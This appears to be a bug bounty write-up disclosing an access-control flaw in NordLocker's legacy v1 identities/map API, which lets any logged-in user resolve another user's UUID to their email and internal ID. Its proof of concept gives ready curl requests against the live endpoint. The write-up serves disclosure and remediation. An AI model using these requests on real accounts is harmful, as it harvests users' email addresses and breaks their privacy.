---
title: "NordLocker: IDOR in legacy v1 identities/map endpoint exposes users email via identity UUID"
date: 2026-11-29 00:00:00 +0000
categories: [Web, IDOR]
tags: [bugbounty, api, idor, broken-access-control, nordlocker]
description: "A legacy v1 API route returns any user's email and internal user ID from an identity UUID, while the v2 route already blocks the same request."
---
 
## Target
 
`api.nordlocker.com`: the backend API of [NordLocker](https://nordlocker.com), an end-to-end encrypted cloud storage and file sharing service from Nord Security (the company behind NordVPN). Files are encrypted on the user's device and shared through lockers or share links, so account privacy is a core promise of the product.
 
## Summary
 
`GET /v1/users/identities/map` performs no ownership or relationship check between the authenticated caller and the requested identity. Given any account's `identity_id` (a v4 UUID), any authenticated user, including a free account with no shared items, no organization membership and no prior interaction, receives that account's **email address** and **internal numeric `user_id`**.
 
The v2 equivalent (`GET /v2/users/identities/map`) already implements the correct check and returns `404 Not Found` for the exact same request, with the same UUID and the same token. The authorization fix exists in v2 but was never applied to the legacy v1 route, which remains fully reachable and functional.
 
I confirmed this against two independent, unrelated pairs of accounts, with no relationship (no shared files, links or organization) between either pair.
 
## Background
 
The endpoint resolves identity UUIDs into account details. The batched `identityIds[]` parameter accepts one or more UUIDs and returns a map keyed by the internal user ID.
 
A valid Bearer token is required, so the endpoint authenticates the caller. The problem is that it never authorizes the specific lookup: it does not ask whether the caller has any legitimate relationship (self, active share, organization membership, pending invitation) with the identity being requested.
## Proof of Concept
 
### TL;DR
 
| # | Request | Result | What it proves |
|---|---------|--------|----------------|
| 1 | v1 + attacker token + victim's UUID | `200 OK` → returns victim's email | Any user can resolve any other user's email from their UUID alone |
| 2 | v2 + same token + same victim UUID | `404 Not Found` | v2 already enforces the correct relationship check |
| 3 | v1 + attacker token + own UUID | `200 OK` → returns own email | Control: self-lookups work as expected |
| 4 | v1 + attacker token + random UUID | `200 OK` → `[]` | The endpoint distinguishes real from fake UUIDs |
| 5 | No `Authorization` header | `401 Unauthorized` | A valid session is required, but not a valid relationship |
| 6 | No `identityIds` param | `400 Bad Request` | The parameter is what triggers the lookup |
 
### Step 1: Resolve a victim's email from their UUID (Pair 1)
 
```bash
curl -s \
  -H "Authorization: Bearer token:<ATTACKER_TOKEN>" \
  -H "Accept: application/json" \
  "https://api.nordlocker.com/v1/users/identities/map?identityIds[]=<VICTIM_UUID>" | jq
```
 
```json
{
  "11633228": {
    "identity_id": "XXXXXXXX-6781-4cf3-914f-XXXXXXXX",
    "email": "XXXXXXXXXXXXXX@gmail.com"
  }
}
```
 
The response returns the victim's email and the internal numeric `user_id` (the object key), even though the two accounts have nothing in common.
 
### Step 2: Control, own UUID
 
```bash
curl -s \
  -H "Authorization: Bearer token:<ATTACKER_TOKEN>" \
  "https://api.nordlocker.com/v1/users/identities/map?identityIds[]=<OWN_UUID>" | jq
```
 
```json
{"11632964":{"identity_id":"XXXXXX-26db-4a2a-b67d-XXXXXXX","email":"XXXXXXX@gmail.com"}}
```

![Control request with own UUID](/assets/img/posts/2026-11-28_14-19.png)

_Control: own UUID_
 
### Step 3: Control, random UUID
 
```bash
curl -s -H "Authorization: Bearer token:<ATTACKER_TOKEN>" \
  "https://api.nordlocker.com/v1/users/identities/map?identityIds[]=$(uuidgen)"
```
 
![Control request with own UUID](/assets/img/posts/2026-11-28_14-17.png)

_Control: random UUID returns an empty result_
 
### Step 4: v1 vs v2 (same UUID, same caller, only the version differs)
 
```http
GET /v2/users/identities/map?identityIds[]=<VICTIM_UUID> HTTP/2
```
 
→ `404 Not Found`
 
![v2 returns 404 Not Found](/assets/img/posts/2026-11-28_14-21.png)

_v2 correctly rejects the lookup_
 
```http
GET /v1/users/identities/map?identityIds[]=<VICTIM_UUID> HTTP/2
```
 
→ `200 OK` with the victim's `identity_id` and `email`.
 
The only difference between the two requests is the API version in the path, which shows the check exists server-side and is simply missing on the legacy route.
 
## Root Cause
 
The v1 endpoint **authenticates** the caller but does not **authorize** the specific lookup. It never verifies whether the caller has a relationship (self, active share, organization membership, pending invitation) with the requested identity, so any valid session can resolve any valid UUID.
 
Because v2 performs this check correctly, this is a missing-parity gap between API versions rather than an intentional design choice.
 
## Impact
 
- Any authenticated user, including a free account, can map an identity UUID to the owner's **email address** and **internal numeric user ID**.
- The `identityIds[]` parameter is batched, so multiple identities can be resolved in a single request.
- Email addresses are PII, and linking a UUID to an email breaks the anonymity that identity UUIDs are meant to provide. Exploitation requires knowing the target's UUID; any other place where the application exposes UUIDs to third parties makes this lookup more useful to an attacker (see the last remediation point).
## Remediation
 
1. **Primary fix:** apply the authorization check already present in `GET /v2/users/identities/map` (returns `404` for identities outside the caller's relationship) to the legacy `GET /v1/users/identities/map` endpoint, or deprecate/block v1 entirely if no client still depends on it.
2. Authorize each requested identity against the caller's actual relationship to it (self, active share, organization membership, pending invitation) before returning email or any other PII.
3. Consider removing, or strictly rate-limiting and audit-logging, the batched `identityIds[]` form.
4. Audit `GET /v1/share-links/{id}/public`: consider whether `created_by.identity_id` needs to be exposed to recipients at all, given the product's stated goal of keeping share-link owners anonymous.
5. Review other v1 endpoints for similar authorization regressions relative to their v2 counterparts, as this pattern (fix applied to the new version, old version left reachable) may not be isolated to this endpoint.
## Takeaways
 
When an API ships a new version, security fixes must be backported to, or enforced across, every version that remains reachable. Comparing the behavior of v1 and v2 for the same request is a quick and effective way to spot authorization regressions during testing.
